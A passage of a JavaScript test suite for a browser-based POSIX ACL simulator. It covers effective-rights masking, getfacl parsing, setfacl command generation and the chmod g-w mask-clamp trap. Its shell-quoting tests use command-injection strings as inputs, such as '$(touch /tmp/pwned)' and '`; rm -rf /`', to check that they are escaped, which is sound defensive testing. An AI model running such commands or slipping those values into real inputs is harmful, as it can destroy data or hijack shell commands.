      equal(groupObj.masked, true, `group:: masked flag ${entryPerms.toString(8)}`);

      // named group IS masked
      equal(namedGroup.effective, expected, `named group ${entryPerms.toString(8)} & ${maskPerms.toString(8)}`);
      equal(namedGroup.masked, true, `named group masked flag ${entryPerms.toString(8)}`);

      // mask:: reports its own perms
      equal(maskEntry.effective, maskPerms, `mask:: ${maskPerms.toString(8)}`);
      equal(maskEntry.masked, false, `mask:: masked flag`);

      // Verify lostBits calculation
      if (expected !== entryPerms) {
        equal(namedUser.lostBits, entryPerms & ~expected, `lostBits ${entryPerms.toString(8)} & ${maskPerms.toString(8)}`);
      } else {
        equal(namedUser.lostBits, 0, `no lostBits ${entryPerms.toString(8)} & ${maskPerms.toString(8)}`);
      }

      combinations += 1;
    }
  }
  equal(combinations, 64, 'exactly 64 combinations tested');
});

test('ACL engine: entryLabel and entryKey produce canonical POSIX.1e strings', () => {
  equal(aclEngine.entryLabel({ tag: 'user', qualifier: '', perms: 7 }), 'user::');
  equal(aclEngine.entryLabel({ tag: 'user', qualifier: 'bob', perms: 7 }), 'user:bob:');
  equal(aclEngine.entryLabel({ tag: 'group', qualifier: '', perms: 7 }), 'group::');
  equal(aclEngine.entryLabel({ tag: 'group', qualifier: 'devs', perms: 7 }), 'group:devs:');
  equal(aclEngine.entryLabel({ tag: 'mask', qualifier: '', perms: 7 }), 'mask::');
  equal(aclEngine.entryLabel({ tag: 'other', qualifier: '', perms: 7 }), 'other::');

  equal(aclEngine.entryKey({ tag: 'user', qualifier: '', perms: 7 }), 'user:');
  equal(aclEngine.entryKey({ tag: 'user', qualifier: 'bob', perms: 7 }), 'user:bob');
  equal(aclEngine.entryKey({ tag: 'mask', qualifier: '', perms: 7 }), 'mask:');
});

test('ACL engine: findEntry and findMask locate entries correctly', () => {
  const entries = aclEngine.normalizeAcl([
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'user', qualifier: 'bob', perms: 5 },
    { tag: 'group', qualifier: '', perms: 5 },
    { tag: 'mask', qualifier: '', perms: 7 },
    { tag: 'other', qualifier: '', perms: 0 }
  ]);
  const bob = aclEngine.findEntry(entries, 'user', 'bob');
  ok(bob !== null);
  equal(bob.perms, 5);
  equal(aclEngine.findEntry(entries, 'user', 'missing'), null);
  const mask = aclEngine.findMask(entries);
  ok(mask !== null);
  equal(mask.perms, 7);
});

test('ACL engine: parseAclText parses getfacl-style output and rejects malformed input', () => {
  const text = [
    '# file: /srv/releases',
    '# owner: root',
    '# group: root',
    'user::rwx',
    'user:deploybot:rwx',
    'group::r-x',
    'group:developers:rwx',
    'mask::rwx',
    'other::---'
  ].join('\n');
  const entries = aclEngine.parseAclText(text);
  equal(entries.length, 6);
  equal(entries[0].tag, 'user');
  equal(entries[0].qualifier, '');
  equal(entries[0].perms, 7);
  equal(entries[1].qualifier, 'deploybot');
  equal(entries[4].tag, 'mask');

  // Round-trip through formatAclLines
  const lines = aclEngine.formatAclLines(entries);
  deepEqual(lines, [
    'user::rwx',
    'user:deploybot:rwx',
    'group::r-x',
    'group:developers:rwx',
    'mask::rwx',
    'other::---'
  ]);

  // Reject malformed
  throws(() => aclEngine.parseAclText(''));
  throws(() => aclEngine.parseAclText('not an acl line'));
  throws(() => aclEngine.parseAclText('user::rw'));
  throws(() => aclEngine.parseAclText('user::rwx\ninvalid'));
  throws(() => aclEngine.parseAclText(null));
  throws(() => aclEngine.parseAclText('x'.repeat(9000)));
});

test('ACL engine: parseAclText strips trailing #effective: comments from real getfacl output', () => {
  const text = [
    '# file: foo',
    '# owner: root',
    '# group: root',
    'user::rw-',
    'user:deploy:rwx\t\t#effective:r-x',
    'group::r-x',
    'group:auditors:rwx              #effective:r-x',
    'mask::r-x',
    'other::r--'
  ].join('\n');
  const entries = aclEngine.parseAclText(text);
  equal(entries.length, 6);
  equal(entries[0].tag, 'user');
  equal(entries[0].qualifier, '');
  equal(entries[0].perms, 6);
  equal(entries[1].tag, 'user');
  equal(entries[1].qualifier, 'deploy');
  equal(entries[1].perms, 7);
  equal(entries[3].tag, 'group');
  equal(entries[3].qualifier, 'auditors');
  equal(entries[3].perms, 7);
  equal(entries[4].tag, 'mask');
  equal(entries[4].perms, 5);

  const roundTrip = aclEngine.formatAclLines(entries);
  deepEqual(roundTrip, [
    'user::rw-',
    'user:deploy:rwx',
    'group::r-x',
    'group:auditors:rwx',
    'mask::r-x',
    'other::r--'
  ]);
});

test('ACL engine: getfaclPreview renders header, entries, and effective-rights comments', () => {
  const entries = [
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'user', qualifier: 'deploybot', perms: 7 },
    { tag: 'group', qualifier: '', perms: 5 },
    { tag: 'mask', qualifier: '', perms: 5 },
    { tag: 'other', qualifier: '', perms: 0 }
  ];
  const preview = aclEngine.getfaclPreview(entries, '/srv/releases/current');
  const lines = preview.split('\n');
  equal(lines[0], '# file: /srv/releases/current');
  equal(lines[1], '# owner: owner');
  equal(lines[2], '# group: group');
  ok(lines.includes('user::rwx'));
  ok(lines.includes('user:deploybot:rwx #effective:r-x'));
  ok(lines.includes('group::r-x'));
  ok(lines.includes('mask::r-x'));
  ok(lines.includes('other::---'));

  // Default target name
  const defaultPreview = aclEngine.getfaclPreview(entries);
  ok(defaultPreview.includes('# file: path'));
});

test('ACL engine: shellQuote handles safe, hostile, and edge-case inputs', () => {
  equal(aclEngine.shellQuote('simple'), 'simple');
  equal(aclEngine.shellQuote('/srv/releases/current'), '/srv/releases/current');
  equal(aclEngine.shellQuote('user:name'), 'user:name');
  equal(aclEngine.shellQuote('file.txt'), 'file.txt');
  equal(aclEngine.shellQuote('a-b_c.d'), 'a-b_c.d');
  equal(aclEngine.shellQuote(''), "''");
  equal(aclEngine.shellQuote('with space'), "'with space'");
  equal(aclEngine.shellQuote('with;semicolon'), "'with;semicolon'");
  equal(aclEngine.shellQuote('with$(cmd)'), "'with$(cmd)'");
  equal(aclEngine.shellQuote('with`backtick`'), "'with`backtick`'");
  equal(aclEngine.shellQuote("it's"), "'it'\\''s'");
  equal(aclEngine.shellQuote('with"double"'), "'with\"double\"'");
  equal(aclEngine.shellQuote('with\nnl'), "'with\nnl'");
  equal(aclEngine.shellQuote('-R'), '-R');
  equal(aclEngine.shellQuote('$(touch /tmp/pwned)'), "'$(touch /tmp/pwned)'");
  equal(aclEngine.shellQuote('`; rm -rf /`'), "'`; rm -rf /`'");
});

test('ACL engine: setfaclCommand generates safe shell-quoted commands', () => {
  const entries = [
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'user', qualifier: 'deploybot', perms: 7 },
    { tag: 'group', qualifier: '', perms: 5 },
    { tag: 'mask', qualifier: '', perms: 7 },
    { tag: 'other', qualifier: '', perms: 0 }
  ];

  const cmd = aclEngine.setfaclCommand(entries, '/srv/releases/current');
  equal(cmd, 'setfacl --set=user::rwx,user:deploybot:rwx,group::r-x,mask::rwx,other::--- /srv/releases/current');

  // Hostile target name is quoted
  const hostile = aclEngine.setfaclCommand(entries, 'target; rm -rf /');
  ok(hostile.includes("'target; rm -rf /'"));
  ok(!hostile.includes('; rm -rf / /srv'));

  // Leading dash target gets ./ prefix
  const dash = aclEngine.setfaclCommand(entries, '-R');
  ok(dash.includes('./-R'));

  // Hostile target with command substitution
  const substitution = aclEngine.setfaclCommand(entries, '$(touch /tmp/pwned)');
  ok(substitution.includes("'$(touch /tmp/pwned)'"));

  // setfaclModifyCommands generates one -m per entry
  const modifyCmds = aclEngine.setfaclModifyCommands(entries, '/srv/releases');
  equal(modifyCmds.length, 5);
  ok(modifyCmds[0].includes('setfacl -m'));
  ok(modifyCmds[0].includes('user::rwx'));
});

test('ACL engine: parseGroupOperation parses chmod group operation strings', () => {
  deepEqual(aclEngine.parseGroupOperation('g-w'), { operator: '-', perms: 2 });
  deepEqual(aclEngine.parseGroupOperation('g+w'), { operator: '+', perms: 2 });
  deepEqual(aclEngine.parseGroupOperation('g=rx'), { operator: '=', perms: 5 });
  deepEqual(aclEngine.parseGroupOperation('g+rwx'), { operator: '+', perms: 7 });
  deepEqual(aclEngine.parseGroupOperation('g-r'), { operator: '-', perms: 4 });
  deepEqual(aclEngine.parseGroupOperation('g-x'), { operator: '-', perms: 1 });
  deepEqual(aclEngine.parseGroupOperation('g='), { operator: '=', perms: 0 });

  deepEqual(aclEngine.parseGroupOperation('g-'), { operator: '-', perms: 0 });
  deepEqual(aclEngine.parseGroupOperation('g+'), { operator: '+', perms: 0 });

  throws(() => aclEngine.parseGroupOperation('u-w'));
  throws(() => aclEngine.parseGroupOperation('g'));
  throws(() => aclEngine.parseGroupOperation('g-q'));
  throws(() => aclEngine.parseGroupOperation('g-rwxa'));
  throws(() => aclEngine.parseGroupOperation(''));
  throws(() => aclEngine.parseGroupOperation(null));
});

test('ACL engine: chmod g-w mask-clamp trap silently strips write from named users', () => {
  // The classic Linux sysadmin trap: on a file with an extended ACL, the
  // st_mode group bits map to mask::, not group::. So chmod g-w rewrites
  // mask:: and clamps every named user, named group, and the owning group.
  const entries = [
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'user', qualifier: 'deploybot', perms: 7 },
    { tag: 'group', qualifier: '', perms: 5 },
    { tag: 'group', qualifier: 'developers', perms: 7 },
    { tag: 'mask', qualifier: '', perms: 7 },
    { tag: 'other', qualifier: '', perms: 0 }
  ];

  const trap = aclEngine.applyChmodGroup(entries, { operator: '-', perms: 2 });

  // Mask changed from rwx to r-x
  equal(trap.beforeMask.perms, 7);
  equal(trap.beforeMask.text, 'rwx');
  equal(trap.afterMask.perms, 5);
  equal(trap.afterMask.text, 'r-x');
  equal(trap.maskChanged, true);

  // group:: entry is UNCHANGED (still r-x)
  equal(trap.groupEntryUnchanged, true);
  equal(trap.groupEntryPerms, 5);
  equal(trap.groupEntryText, 'r-x');

  // Trap sprung: named user and named group lost write
  equal(trap.trapSprung, true);
  equal(trap.clampedEntries.length, 3);

  const deploybot = trap.clampedEntries.find((e) => e.label === 'user:deploybot:');
  ok(deploybot);
  equal(deploybot.beforeText, 'rwx');
  equal(deploybot.afterText, 'r-x');
  equal(deploybot.lostBits, 2);
  equal(deploybot.lostText, '-w-');

  const developers = trap.clampedEntries.find((e) => e.label === 'group:developers:');
  ok(developers);
  equal(developers.beforeText, 'rwx');
  equal(developers.afterText, 'r-x');
  equal(developers.lostBits, 2);

  // user:: and other:: are NOT in the clamped list (never masked)
  const userObj = trap.clampedEntries.find((e) => e.label === 'user::');
  equal(userObj, undefined);
  const otherObj = trap.clampedEntries.find((e) => e.label === 'other::');
  equal(otherObj, undefined);

  // Summary mentions the trap
  ok(trap.summary.includes('chmod g-w'));
  ok(trap.summary.includes('mask::'));
  ok(trap.summary.includes('rwx'));
  ok(trap.summary.includes('r-x'));
  ok(trap.summary.includes('group::'));
});

test('ACL engine: chmod g+w and g=rx operations on mask behave correctly', () => {
  const entries = [
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'user', qualifier: 'bob', perms: 5 },
    { tag: 'group', qualifier: '', perms: 4 },
    { tag: 'mask', qualifier: '', perms: 4 },
    { tag: 'other', qualifier: '', perms: 0 }
  ];

  // g+w adds write to mask
  const plus = aclEngine.applyChmodGroup(entries, { operator: '+', perms: 2 });
  equal(plus.afterMask.perms, 6);
  equal(plus.afterMask.text, 'rw-');

  // g=rx sets mask to r-x
  const assign = aclEngine.applyChmodGroup(entries, { operator: '=', perms: 5 });
  equal(assign.afterMask.perms, 5);
  equal(assign.afterMask.text, 'r-x');

  // g-r removes read from mask, clamping bob from r-x to ---
  const minusRead = aclEngine.applyChmodGroup(entries, { operator: '-', perms: 4 });
  equal(minusRead.afterMask.perms, 0);
  equal(minusRead.trapSprung, true);
  const bob = minusRead.clampedEntries.find((e) => e.label === 'user:bob:');
  ok(bob);
  equal(bob.beforeText, 'r--');
  equal(bob.afterText, '---');

  // Operation that changes nothing
  const noop = aclEngine.applyChmodGroup(entries, { operator: '+', perms: 4 });
  equal(noop.maskChanged, false);
  equal(noop.trapSprung, false);

  // Requires a mask entry
  const noMask = [
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'group', qualifier: '', perms: 5 },
    { tag: 'other', qualifier: '', perms: 0 }
  ];
  throws(() => aclEngine.applyChmodGroup(noMask, { operator: '-', perms: 2 }), /mask/);

  // Invalid operator
  throws(() => aclEngine.applyChmodGroup(entries, { operator: 'x', perms: 2 }));
  throws(() => aclEngine.applyChmodGroup(entries, { operator: '-', perms: 8 }));
});

test('ACL engine: recalculateMask computes union of all masked entries', () => {
  const entries = [
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'user', qualifier: 'bob', perms: 5 },
    { tag: 'group', qualifier: '', perms: 4 },
    { tag: 'group', qualifier: 'devs', perms: 3 },
    { tag: 'mask', qualifier: '', perms: 7 },
    { tag: 'other', qualifier: '', perms: 0 }
  ];

  const recalc = aclEngine.recalculateMask(entries);
  // Union of masked entries: bob(5) | group::(4) | devs(3) = 5|4|3 = 7
  equal(recalc.recalculatedMask, 7);
  equal(recalc.recalculatedText, 'rwx');
  equal(recalc.currentMask, 7);
  equal(recalc.needsUpdate, false);

  // When mask is too restrictive
  const restrictive = [
    { tag: 'user', qualifier: '', perms: 7 },
    { tag: 'user', qualifier: 'bob', perms: 7 },
    { tag: 'group', qualifier: '', perms: 5 },
    { tag: 'mask', qualifier: '', perms: 1 },
    { tag: 'other', qualifier: '', perms: 0 }
  ];
  const recalc2 = aclEngine.recalculateMask(restrictive);
  equal(recalc2.recalculatedMask, 7);
  equal(recalc2.currentMask, 1);
  equal(recalc2.needsUpdate, true);
});

test('ACL engine: all 5 presets load with valid entries and expected properties', () => {
  equal(aclEngine.ACL_PRESETS.length, 5);
  ok(Object.isFrozen(aclEngine.ACL_PRESETS));

  const expectedIds = [
    'deploy-bot-shared-release',
    'chmod-gw-mask-clamp-trap',
    'web-root-readonly-auditor',
    'sudoers-backup-lockout',
    'ci-runner-cache-poisoning'
  ];
  for (const id of expectedIds) {
    const preset = aclEngine.aclPresetById(id);
    ok(preset !== null, `preset ${id} exists`);
    ok(preset.title.length > 5, `preset ${id} has title`);
    ok(preset.targetName.length > 0, `preset ${id} has target`);
    ok(preset.description.length > 20, `preset ${id} has description`);
    ok(preset.entries.length >= 5, `preset ${id} has enough entries`);
    ok(Object.isFrozen(preset), `preset ${id} is frozen`);
    ok(Object.isFrozen(preset.entries), `preset ${id} entries frozen`);

    // Entries must be valid
    const normalized = aclEngine.normalizeAcl(preset.entries);
    equal(normalized.length, preset.entries.length, `preset ${id} entries valid`);
  }

  equal(aclEngine.aclPresetById('nonexistent'), null);

  // The trap preset has a trapOperation
  const trapPreset = aclEngine.aclPresetById('chmod-gw-mask-clamp-trap');
  ok(trapPreset.trapOperation);
  equal(trapPreset.trapOperation.operator, '-');
  equal(trapPreset.trapOperation.perms, 2);
});

test('ACL engine: chmod-gw-mask-clamp-trap preset demonstrates the classic trap', () => {
  const preset = aclEngine.aclPresetById('chmod-gw-mask-clamp-trap');
  const trap = aclEngine.applyChmodGroup(preset.entries, preset.trapOperation);
  equal(trap.trapSprung, true);
  ok(trap.clampedEntries.length > 0);
  // At least one named user loses write
  const namedUserClamped = trap.clampedEntries.some((e) => e.label.startsWith('user:') && e.label !== 'user::' && e.lostBits & 2);
  ok(namedUserClamped, 'named user loses write bit');
});

test('ACL engine: simulateAcl integrates effective rights, getfacl, setfacl, and trap', () => {
  const preset = aclEngine.aclPresetById('deploy-bot-shared-release');
  const sim = aclEngine.simulateAcl({
    entries: preset.entries,
    targetName: preset.targetName
  });

  ok(sim.entries.length > 0);
  ok(sim.effective.length === sim.entries.length);
  ok(sim.mask !== null);
  ok(sim.getfacl.includes('# file:'));
  ok(sim.setfaclSet.startsWith('setfacl --set='));
  ok(Array.isArray(sim.setfaclModify));
  ok(sim.maskRecalculation);
  equal(sim.trap, null);

  // With a group operation
  const simWithTrap = aclEngine.simulateAcl({
    entries: preset.entries,
    targetName: preset.targetName,
    groupOperation: 'g-w'
  });
  ok(simWithTrap.trap !== null);

  // With string group operation
  const simString = aclEngine.simulateAcl({
    entries: preset.entries,
    targetName: preset.targetName,
    groupOperation: 'g-w'
  });
  ok(simString.trap !== null);
});

test('ACL engine: simulateAcl getfacl reflects post-operation entries after chmod g-w mask clamp', () => {
  const preset = aclEngine.aclPresetById('chmod-gw-mask-clamp-trap');
  ok(preset !== null);

  // Without a group operation, getfacl shows the original entries
  const simNoOp = aclEngine.simulateAcl({
    entries: preset.entries,
    targetName: preset.targetName
  });
  equal(simNoOp.trap, null);
  ok(simNoOp.getfacl.includes('mask::rwx'));
  equal(simNoOp.getfacl.includes('#effective:'), false);
  equal(simNoOp.getfacl, simNoOp.baselineGetfacl);

  // With chmod g-w, the mask clamps from rwx to r-x and getfacl must show
  // the post-operation state with #effective:r-x on clamped named entries.
  const simTrap = aclEngine.simulateAcl({
    entries: preset.entries,
    targetName: preset.targetName,
    groupOperation: 'g-w'
  });
  ok(simTrap.trap !== null);
  equal(simTrap.trap.trapSprung, true);
  equal(simTrap.trap.afterMask.text, 'r-x');

  // getfacl reflects the POST-operation entries
  ok(simTrap.getfacl.includes('mask::r-x'), 'getfacl shows clamped mask::r-x');
  ok(simTrap.getfacl.includes('user:deploybot:rwx #effective:r-x'), 'getfacl shows #effective:r-x on user:deploybot:rwx');
  ok(simTrap.getfacl.includes('group:developers:rwx #effective:r-x'), 'getfacl shows #effective:r-x on group:developers:rwx');

  // baselineGetfacl preserves the PRE-operation view
  ok(simTrap.baselineGetfacl.includes('mask::rwx'), 'baselineGetfacl shows original mask::rwx');
  equal(simTrap.baselineGetfacl.includes('#effective:'), false, 'baselineGetfacl has no #effective comments');
  notEqual(simTrap.getfacl, simTrap.baselineGetfacl, 'getfacl differs from baselineGetfacl after trap');

  // user:: and other:: are never masked, so they show no #effective comment
  const getfaclLines = simTrap.getfacl.split('\n');
  const userObjLine = getfaclLines.find((line) => line.startsWith('user::'));
  ok(userObjLine !== undefined);
  equal(userObjLine.includes('#effective:'), false, 'user:: is never masked');
  const otherLine = getfaclLines.find((line) => line.startsWith('other::'));
  ok(otherLine !== undefined);
  equal(otherLine.includes('#effective:'), false, 'other:: is never masked');
});

test('ACL engine: simulateAcl getfacl post-op preview works with object groupOperation too', () => {
  const preset = aclEngine.aclPresetById('chmod-gw-mask-clamp-trap');
  const sim = aclEngine.simulateAcl({
    entries: preset.entries,
    targetName: preset.targetName,
    groupOperation: { operator: '-', perms: 2 }
  });
  ok(sim.trap !== null);
  ok(sim.getfacl.includes('mask::r-x'));
  ok(sim.getfacl.includes('user:deploybot:rwx #effective:r-x'));
  ok(sim.baselineGetfacl.includes('mask::rwx'));
});

test('ACL engine: exports are present and frozen', () => {
  ok(typeof aclEngine.computeEffective === 'function');
  ok(typeof aclEngine.parseAclText === 'function');
  ok(typeof aclEngine.formatAclLines === 'function');
  ok(typeof aclEngine.getfaclPreview === 'function');
  ok(typeof aclEngine.setfaclCommand === 'function');
  ok(typeof aclEngine.setfaclModifyCommands === 'function');
  ok(typeof aclEngine.applyChmodGroup === 'function');
  ok(typeof aclEngine.parseGroupOperation === 'function');
  ok(typeof aclEngine.recalculateMask === 'function');
  ok(typeof aclEngine.simulateAcl === 'function');
  ok(typeof aclEngine.shellQuote === 'function');
  ok(typeof aclEngine.aclPresetById === 'function');
  ok(typeof aclEngine.normalizeAcl === 'function');
  ok(typeof aclEngine.normalizeEntry === 'function');
  ok(typeof aclEngine.formatPermText === 'function');
  ok(typeof aclEngine.parsePermText === 'function');
  ok(typeof aclEngine.permLetters === 'function');
  ok(Array.isArray(aclEngine.ACL_PRESETS));
  ok(Object.isFrozen(aclEngine.ACL_PRESETS));
  equal(aclEngine.PERM_READ, 4);
  equal(aclEngine.PERM_WRITE, 2);
  equal(aclEngine.PERM_EXECUTE, 1);
  equal(aclEngine.PERM_ALL, 7);
  equal(aclEngine.PERM_NONE, 0);
});

test('ACL engine: attaches as browser global without requiring a DOM', () => {
  const source = readProjectFile('src/acl_engine.js');
  const sandbox = {};
  vm.runInNewContext(source, sandbox, { filename: 'acl_engine.js' });
  ok(sandbox.ChmodMapAclEngine);
  equal(sandbox.ChmodMapAclEngine.formatPermText(5), 'r-x');
  equal(sandbox.ChmodMapAclEngine.ACL_PRESETS.length, 5);
});

test('ACL lab UI elements exist in index.html and are wired in app.js', () => {
  const html = readProjectFile('index.html');
  const app = readProjectFile('src/app.js');

  for (const id of [
    'aclLabPanel', 'aclPresetRow', 'aclTargetInput', 'aclGroupOpInput',
    'aclSimulateTrapButton', 'aclError', 'aclEntriesTable', 'aclDiagram',
    'aclTrapResult', 'aclGetfaclOutput', 'aclSetfaclOutput',
    'aclCopyGetfacl', 'aclCopySetfacl'
  ]) {
    ok(html.includes('id="' + id + '"'), 'index.html missing #' + id);
    ok(app.includes("byId('" + id + "')"), 'app.js missing byId for ' + id);
  }

  ok(html.includes('href="#aclLabPanel"'));
  ok(html.includes('src/acl_engine.js'));
  ok(app.includes('ChmodMapAclEngine'));
  ok(app.includes('aclEngine.simulateAcl'));
  ok(app.includes('aclEngine.ACL_PRESETS'));
  ok(app.includes('renderAclLab'));
  ok(app.includes('renderAclPresetRow'));
  ok(app.includes('renderAclEntriesTable'));
  ok(app.includes('renderAclDiagram'));
  ok(app.includes('renderAclTrapResult'));
});

test('ACL lab rendering uses createElement, createElementNS, and textContent, never innerHTML with user data', () => {
  const app = readProjectFile('src/app.js');
  const aclStart = app.indexOf('function renderAclPresetRow');
  const aclEnd = app.indexOf('function wireEvents');
  ok(aclStart !== -1);
  ok(aclEnd !== -1);
  const aclCode = app.slice(aclStart, aclEnd);
  equal(aclCode.includes('innerHTML'), false, 'ACL lab code must not use innerHTML');
  equal(aclCode.includes('insertAdjacentHTML'), false, 'ACL lab code must not use insertAdjacentHTML');
  equal(aclCode.includes('outerHTML'), false, 'ACL lab code must not use outerHTML');
  equal(aclCode.includes('document.write'), false, 'ACL lab code must not use document.write');
  ok(aclCode.includes('createElement'));
  ok(aclCode.includes('createElementNS'));
  ok(aclCode.includes('textContent'));
});

test('ACL lab CSS classes exist for all rendered elements', () => {
  const css = readProjectFile('styles.css');
  for (const cls of [
    'acl-preset-row', 'acl-preset-button', 'acl-lab-controls',
    'acl-entries-table', 'acl-table', 'acl-row-clamped',
    'acl-perms-cell', 'acl-masked-cell', 'acl-effective-cell',
    'acl-status-badge', 'acl-status-clamped', 'acl-status-pass', 'acl-status-direct',
    'acl-diagram', 'acl-diagram-header', 'acl-diagram-label',
    'acl-diagram-cell', 'acl-cell-raw', 'acl-cell-mask',
    'acl-cell-effective', 'acl-cell-clamped', 'acl-diagram-cell-text',
    'acl-text-clamped', 'acl-diagram-and', 'acl-diagram-bypass',
    'acl-diagram-clamped-note', 'acl-mask-ceiling-line', 'acl-mask-ceiling-label',
    'acl-diagram-legend', 'acl-trap-result', 'acl-trap-note',
    'acl-trap-card', 'acl-trap-sprung', 'acl-trap-safe',
    'acl-trap-heading', 'acl-trap-summary', 'acl-trap-list', 'acl-trap-item',
    'acl-output-grid', 'acl-output-card', 'acl-output-label',
    'acl-getfacl-output', 'acl-setfacl-output'
  ]) {
    ok(css.includes('.' + cls), 'styles.css missing .' + cls);
  }
});

test('ACL lab preset buttons meet 44px minimum touch target', () => {
  const css = readProjectFile('styles.css').replace(/\/\*[\s\S]*?\*\//g, '');
  ok(/\.acl-preset-button\s*\{[^}]*min-height:\s*44px/.test(css), 'acl-preset-button needs min-height: 44px');
});

test('ACL lab print styles hide interactive controls via the 1-page summary card approach', () => {
  const css = readProjectFile('styles.css');
  const printStart = css.indexOf('@media print');
  ok(printStart !== -1);
  const printCss = css.slice(printStart);
  ok(printCss.includes('body > *:not(.print-summary-card)'));
  ok(printCss.includes('.print-summary-card'));
});

test('ACL lab responsive rules exist for mobile viewports', () => {
  const css = readProjectFile('styles.css');
  const mobile780 = css.indexOf('@media (max-width: 780px)');
  ok(mobile780 !== -1);
  const afterMobile = css.slice(mobile780);
  ok(afterMobile.includes('.acl-preset-row'));
  ok(afterMobile.includes('.acl-lab-controls'));
  ok(afterMobile.includes('.acl-output-grid'));
  const mobile430 = css.indexOf('@media (max-width: 430px)');
  ok(mobile430 !== -1);
  const after430 = css.slice(mobile430);
  ok(after430.includes('.acl-diagram'));
  ok(after430.includes('.acl-table'));
});

test('service worker precaches src/acl_engine.js in chmodmap-v20', () => {
  const source = readProjectFile('sw.js');
  ok(source.includes("CACHE_PREFIX + 'v20'"));
  ok(source.includes('./src/acl_engine.js'));
  ok(source.includes('./src/chmod_engine.js'));
  ok(source.includes('./src/app.js'));
});

test('package.json check script includes src/acl_engine.js', () => {
  const packageJson = JSON.parse(readProjectFile('package.json'));
  match(packageJson.scripts.check, /node --check src\/acl_engine\.js/);
  match(packageJson.scripts.check, /node --check src\/chmod_engine\.js/);
  match(packageJson.scripts.check, /node --check src\/app\.js/);
  match(packageJson.scripts.check, /node --check sw\.js/);
  match(packageJson.scripts.check, /node --check tests\/chmodmap\.test\.mjs/);
});

test('ACL trap area renders the empty-state prompt only when no group operation is entered', () => {
  const app = readProjectFile('src/app.js');
  const trapStart = app.indexOf('function renderAclTrapResult(');
  ok(trapStart !== -1);
  const trapEnd = app.indexOf('function renderAclLab(', trapStart);
  ok(trapEnd !== -1);
  const trapSource = app.slice(trapStart, trapEnd);
  ok(trapSource.includes("if (aclLabState.groupOperation.trim() === '')"));
  equal(trapSource.includes("groupOperation.trim() !== ''"), false);

  const sandbox = {
    document: { createElement: (tag) => makeStubElement(tag) },
    elements: { aclTrapResult: makeStubElement('div') },
    aclLabState: { groupOperation: '' }
  };
  vm.runInNewContext(trapSource, sandbox, { filename: 'renderAclTrapResult.js' });
  ok(typeof sandbox.renderAclTrapResult === 'function');

  sandbox.aclLabState.groupOperation = '';
  sandbox.renderAclTrapResult({ trap: null });
  const emptyChildren = sandbox.elements.aclTrapResult.children.slice();
  equal(emptyChildren.length, 1);
  equal(emptyChildren[0].className, 'acl-trap-note');
  ok(emptyChildren[0].textContent.includes('Enter a group operation like g-w'));

  sandbox.aclLabState.groupOperation = 'g-w';
  sandbox.renderAclTrapResult({ trap: null });
  equal(sandbox.elements.aclTrapResult.children.length, 0);

  sandbox.renderAclTrapResult({
    trap: {
      trapSprung: true,
      summary: 'chmod g-w rewrote mask:: and clamped named entries.',
      clampedEntries: [
        { label: 'user:deploybot:', beforeText: 'rwx', afterText: 'r-x', lostBits: 2, lostText: '-w-', gainedBits: 0, gainedText: '' }
      ]
    }
  });
  const cardChildren = sandbox.elements.aclTrapResult.children.slice();
  equal(cardChildren.length, 1);
  ok(cardChildren[0].className.includes('acl-trap-card'));
  ok(cardChildren[0].className.includes('acl-trap-sprung'));
});

test('ACL lab clears the stale trap card when an invalid group operation raises the inline alert', () => {
  const app = readProjectFile('src/app.js');
  function extractFunction(name, nextName) {
    const start = app.indexOf('function ' + name + '(');
    ok(start !== -1, name + ' not found in app.js');
    const end = app.indexOf('function ' + nextName + '(', start);
    ok(end !== -1, nextName + ' not found in app.js');
    return app.slice(start, end);
  }
  const setErrorSource = extractFunction('setError', 'syncInput');
  const labSource = extractFunction('renderAclLab', 'wireEvents');
  ok(labSource.includes("elements.aclTrapResult.textContent = '';"));

  const aclError = makeStubElement('p');
  const aclTrapResult = makeStubElement('div');
  const staleCard = makeStubElement('div');
  staleCard.className = 'acl-trap-card acl-trap-sprung';
  aclTrapResult.appendChild(staleCard);

  const sandbox = {
    aclLabState: {
      entries: [{ tag: 'user', qualifier: '', perms: 7 }],
      targetName: 'path',
      groupOperation: 'g-q',
      trapResult: { trapSprung: true }
    },
    aclEngine: {
      simulateAcl() {
        throw new TypeError('invalid group operation: g-q');
      }
    },
    elements: { aclError, aclTrapResult }
  };
  vm.runInNewContext(setErrorSource + '\n' + labSource + '\nrenderAclLab();', sandbox, { filename: 'renderAclLab.js' });

  equal(aclTrapResult.textContent, '');
  equal(aclTrapResult.children.length, 0);
  equal(sandbox.aclLabState.trapResult, null);
  equal(aclError.hidden, false);
  equal(aclError.textContent, 'invalid group operation: g-q');
});

test('active preset mode text keeps WCAG AA contrast on the active button background in both themes', () => {
  const css = readProjectFile('styles.css');
  function escapeSelector(selector) {
    return selector.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
  }
  function themeBlock(selector) {
    const found = css.match(new RegExp(escapeSelector(selector) + '\\s*\\{([\\s\\S]*?)\\n\\}'));
    ok(found, selector + ' block missing');
    return found[1];
  }
  function token(block, name) {
    const found = block.match(new RegExp('--' + name + ':\\s*(#[0-9a-f]{6})', 'i'));
    ok(found, '--' + name + ' missing');
    return found[1].toLowerCase();
  }
  function ruleBody(selector) {
    const found = css.match(new RegExp('(?:^|\\n)' + escapeSelector(selector) + '\\s*\\{([^}]*)\\}'));
    ok(found, selector + ' rule missing');
    return found[1];
  }
  function colorToken(body) {
    const found = body.match(/color:\s*var\(--([a-z-]+)\)/);
    ok(found, 'rule declares no var() color');
    return found[1];
  }

  const activeBody = ruleBody('.preset-button.is-active');
  const mix = activeBody.match(/color-mix\(in srgb, var\(--accent\) (\d+(?:\.\d+)?)%, var\(--surface-inset\)\)/);
  ok(mix, 'active background must mix accent into surface-inset');
  const mixAlpha = Number(mix[1]) / 100;
  const baseModeToken = colorToken(ruleBody('.preset-mode'));

  const themes = [
    ['dark', themeBlock(':root'), null, 7.0],
    ['light', themeBlock('[data-theme="light"]'), ruleBody('[data-theme="light"] .preset-button.is-active .preset-mode'), 4.5]
  ];
  for (const [name, block, overrideBody, minimum] of themes) {
    const accent = token(block, 'accent');
    const inset = token(block, 'surface-inset');
    const activeBackground = blendHexColors(accent, inset, mixAlpha);
    const modeToken = overrideBody ? colorToken(overrideBody) : baseModeToken;
